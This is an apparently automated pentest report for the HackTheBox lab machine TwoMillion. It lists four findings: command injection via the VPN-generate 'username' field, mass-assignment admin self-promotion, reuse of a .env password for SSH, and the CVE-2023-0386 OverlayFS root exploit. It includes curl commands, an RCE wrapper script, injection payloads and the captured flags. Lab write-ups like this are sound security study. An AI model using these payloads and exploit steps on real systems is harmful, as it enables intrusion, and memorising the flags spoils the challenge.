# TwoMillion (HTB machine 547)

- **Difficulty** 38 (Easy), Linux, free
- **Started** 2026-11-27T01:03:12Z, IP `10.129.138.17`
- **ArTeX task** 83
- **User flag** `0e0c671b1cd7cbed612f25ffe017d655` — accepted
- **Root flag** `3f5cbd3d5cb7d7c0225557625c99f0ab` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 104 blobs referencing `10.129.138.17`.
- ArTeX task `83`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — OS command injection in POST /api/v1/admin/vpn/generate (JSON 'username') executes arbitrary shell commands as www-data on 2million.htb. (finding #160, `os_command_injection`)
  - **high** — PUT /api/v1/admin/settings/update mass-assigns the 'is_admin' field, letting any logged-in user grant themselves admin rights (self-promotion). (finding #161, `mass_assignment`)
  - **medium** — Laravel .env at /var/www/html/.env exposes DB_PASSWORD=<redacted>, which is reused as the OS password of user 'admin' and authenticates over SSH, yielding … (finding #162, `weak_credentials_reuse`)
  - **high** — CVE-2023-0386 OverlayFS SUID copy-up vulnerability on kernel 5.15.70-051570-generic lets a local user 'admin' escalate to root and read /root/root.txt. (finding #163, `local_privilege_escalation`)

## Evidence-backed expansion

### Enumeration

- Asset: 10.129.138.17 (port 80, vhost 2million.htb), PHP application behind nginx, document root /var/www/html. (finding #160)
- Interface: POST /api/v1/admin/vpn/generate (finding #160)
- Parameter: JSON body field username (finding #160)
- Auth context: any session with is_admin=1 (obtainable via PUT /api/v1/admin/settings/update mass assignment — finding #161). (finding #160)
- Version: not fingerprinted beyond the host/kernel banner; the endpoint exists on this instance as deployed for HTB "TwoMillion". (finding #160)
- Asset: 10.129.138.17 — host 2million.htb (nginx + PHP/Laravel; ports 22 and 80). (finding #161)
- Endpoint: PUT /api/v1/admin/settings/update (JSON), documented in the self-describing route list at GET /api/v1 as "Update user settings". (finding #161)
- Parameter: is_admin (mass-assignable); the endpoint also selects the target account by email, so the same code path updates whichever user record is named. (finding #161)
- Authentication required: any valid session (PHPSESSID) from the public registration flow. Role required: none in practice. (finding #161)
- Version: application version not disclosed in the captured responses — unverified; route inventory observed on 2026-11-27. (finding #161)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #160 (critical, `os_command_injection`) — OS command injection in POST /api/v1/admin/vpn/generate (JSON 'username') executes arbitrary shell commands as www-data on 2million.htb.**
- **Attack path:** POST /api/v1/admin/vpn/generate on the TwoMillion host (2million.htb, 10.129.138.17) takes a JSON field username, interpolates it into a shell command that generates an OpenVPN client profile, and returns that command's stdout in the HTTP response. A username containing ; executes arbitrary commands as the web user www-data.
- **Reproduction / commands:** (1) Obtain an admin session. Register with an invite code, log in, then self-promote via the mass-assignment flaw: curl -s --noproxy '*' --resolve '2million.htb:80:10.129.138.17' -b jar.txt \ # -> {"id":13,"username":"neo","is_admin":1} curl -s --noproxy '*' --resolve … (2) Inject a command through the username field: curl -s --noproxy '*' --resolve '2million.htb:80:10.129.138.17' -b jar.txt \ (3) Confirm code execution from the response body (uid=33(www-data) ...). The injected command's stdout is returned directly. (4) (Optional) wrap it for repeated use — rce.sh from the engagement: #!/bin/bash # usage: ./rce.sh "command" CMD="$1" python3 - "$CMD" <<'PY' import json,sys,subprocess cmd=sys.argv[1] payload="x; "+cmd+" 2>&1" body=json.dumps({"username":payload}) …

**Finding #161 (high, `mass_assignment`) — PUT /api/v1/admin/settings/update mass-assigns the 'is_admin' field, letting any logged-in user grant themselves admin rights (self-promotion).**
- **Attack path:** PUT /api/v1/admin/settings/update on the TwoMillion web application (2million.htb, 10.129.138.17:80) accepts an arbitrary is_admin value in its JSON body, and the route is reachable with an ordinary user session. A freshly self-registered, non-privileged account changed its own role to is_admin=1 with a single request and subsequently used admin-only functionality — no re-login, no admin action required.
- **Reproduction / commands:** (1) All requests target the vhost via --resolve (no DNS in the test container): `bash H='--resolve 2million.htb:80:10.129.138.17' # 1. Get an invite code (public endpoint: no auth needed) curl -s --noproxy '*' $H -X POST http://2million.htb/api/v1/invite/generate # -> …

**Finding #162 (medium, `weak_credentials_reuse`) — Laravel .env at /var/www/html/.env exposes DB_PASSWORD=<redacted>, which is reused as the OS password of user 'admin' and authenticates over SSH, yielding user.txt.**
- **Attack path:** The Laravel application on 2million.htb (/var/www/html) stores its production database password in .env, which is readable by the web server user. That password, <password omitted>, is reused for the operating-system account admin, so a web-shell foothold (www-data) converts directly into an interactive SSH login as admin and disclosure of user.txt.
- **Reproduction / commands:** (1) Obtain code execution as www-data on the web host (here: the username field of POST /api/v1/admin/vpn/generate, see finding #160). Verify the identity: GET-equivalent POST to http://2million.htb/api/v1/admin/vpn/generate with {"username":"x; id 2>&1"} → … (2) Read the Laravel environment file through that shell: cat /var/www/html/.env → DB_USERNAME=admin, DB_PASSWORD=<redacted> (3) Authenticate to SSH with the extracted password: <redacted> sshrun.py admin '<password omitted>' 'id; cat user.txt; hostname; sudo -n -l' → uid=1000(admin) ..., flag, hostname 2million, and no sudo rights. (4) Confirm the file is otherwise unreachable: as www-data, ls -la /home/admin/ shows -rw-r----- 1 root admin 33 Nov 27 01:04 user.txt, and cat of it returns nothing to www-data.

**Finding #163 (high, `local_privilege_escalation`) — CVE-2023-0386 OverlayFS SUID copy-up vulnerability on kernel 5.15.70-051570-generic lets a local user 'admin' escalate to root and read /root/root.txt.**
- **Attack path:** The Linux kernel on the target (2million / 10.129.138.17, Ubuntu 22.04.2, kernel 5.15.70-051570-generic) is vulnerable to CVE-2023-0386, an OverlayFS "SUID copy-up" flaw. Any local unprivileged user — here the SSH user admin (uid 1000) — can mount an attacker-controlled FUSE lower/overlay layer inside a user namespace and cause a privileged file to be copied up into the overlay with its SUID bit preserved, then execute it to obtain a root shell. admin used this to reach uid=0(root) and read /root/root.txt.
- **Reproduction / commands:** (1) Confirm the kernel and prerequisites (returns the 5.15.70-051570-generic banner) and that no sudo path exists: uname -a; id; sudo -n -l (2) Confirm an unprivileged user-namespace overlay mount is permitted (must print OVERLAY_OK): unshare -Ur -m sh -c 'mkdir -p /tmp/l /tmp/u /tmp/w /tmp/m; \ mount -t overlay overlay -o lowerdir=/tmp/l,upperdir=/tmp/u,workdir=/tmp/w /tmp/m \ && echo OVERLAY_OK && umount … (3) Fetch the public PoC (xkaneiki/CVE-2023-0386, branch main) and upload exp.c, fuse.c (gc.c is the custom payload below) to /tmp/cve on the target. (4) Compile: gcc fuse.c -o fuse -D_FILE_OFFSET_BITS=64 -pthread -lfuse -ldl

### Privilege escalation

- **Finding #161 (high) — PUT /api/v1/admin/settings/update mass-assigns the 'is_admin' field, letting any logged-in user grant themselves admin rights (self-promotion).:** PUT /api/v1/admin/settings/update on the TwoMillion web application (2million.htb, 10.129.138.17:80) accepts an arbitrary is_admin value in its JSON body, and the route is reachable with an ordinary user session. A freshly self-registered, non-privileged account changed its own role to is_admin=1 with a single request and subsequently used admin-only functionality — no re-login, no admin action required.
- **Finding #162 (medium) — Laravel .env at /var/www/html/.env exposes DB_PASSWORD=<redacted>, which is reused as the OS password of user 'admin' and authenticates over SSH …:** The Laravel application on 2million.htb (/var/www/html) stores its production database password in .env, which is readable by the web server user. That password, <password omitted>, is reused for the operating-system account admin, so a web-shell foothold (www-data) converts directly into an interactive SSH login as admin and disclosure of user.txt.
- **Finding #163 (high) — CVE-2023-0386 OverlayFS SUID copy-up vulnerability on kernel 5.15.70-051570-generic lets a local user 'admin' escalate to root and read …:** The Linux kernel on the target (2million / 10.129.138.17, Ubuntu 22.04.2, kernel 5.15.70-051570-generic) is vulnerable to CVE-2023-0386, an OverlayFS "SUID copy-up" flaw. Any local unprivileged user — here the SSH user admin (uid 1000) — can mount an attacker-controlled FUSE lower/overlay layer inside a user namespace and cause a privileged file to be copied up into the overlay with its SUID bit preserved, then execute it to obtain a root shell. admin used this to reach …

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 547).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=83` has status `done`, completed `2026-11-27T01:09:53.526307+00:00`.
- Findings recorded for this task: 4 (finding IDs #160, #161, #162, #163).
- Measured impact recorded in finding reports: #160: 3 of 3 injected commands returned their output in the same HTTP response (id, whoami, ls /home) — no out-of-band channel required. Executed live against 10.129.138.17 as uid=33(www-data) gid=33(www-data) groups=33(www-data). Same primitive read /var/www/html/.env: 4 of 4 … | #161: Self-promotion success rate: 1 of 1 attempts — PUT with {"email":"neo@htb.local","is_admin":1} returned {"id":13,"username":"neo","is_admin":1} (user id 13, the account created minutes earlier through the public invite/registration flow). Distance from zero access to admin: 4 …

### Source references

- Queue entry: `notes/queue.json` (id 547, slug `twomillion-547`, state `solved`, retired `true`).
- Task record: `data/tasks/83/` (30 files; task name `HTB TwoMillion (10.129.138.17)`).
- Local ARTEX task DB findings: #160, #161, #162, #163.
- Captured transcripts: `data/transcripts/conv-161.jsonl`, `data/transcripts/conv-162.jsonl`, `data/transcripts/conv-163.jsonl`, `data/transcripts/conv-164.jsonl`, `data/transcripts/exp83-planner.jsonl`, `data/transcripts/exp83-worker-i1078.jsonl`, `data/transcripts/exp83-worker-i1087.jsonl`, `data/transcripts/exp83-worker-i1089.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 104 blobs referencing `10.129.138.17`.
- Historical ARTEX run log: `.work/logs/box-547.log` (main checkout).
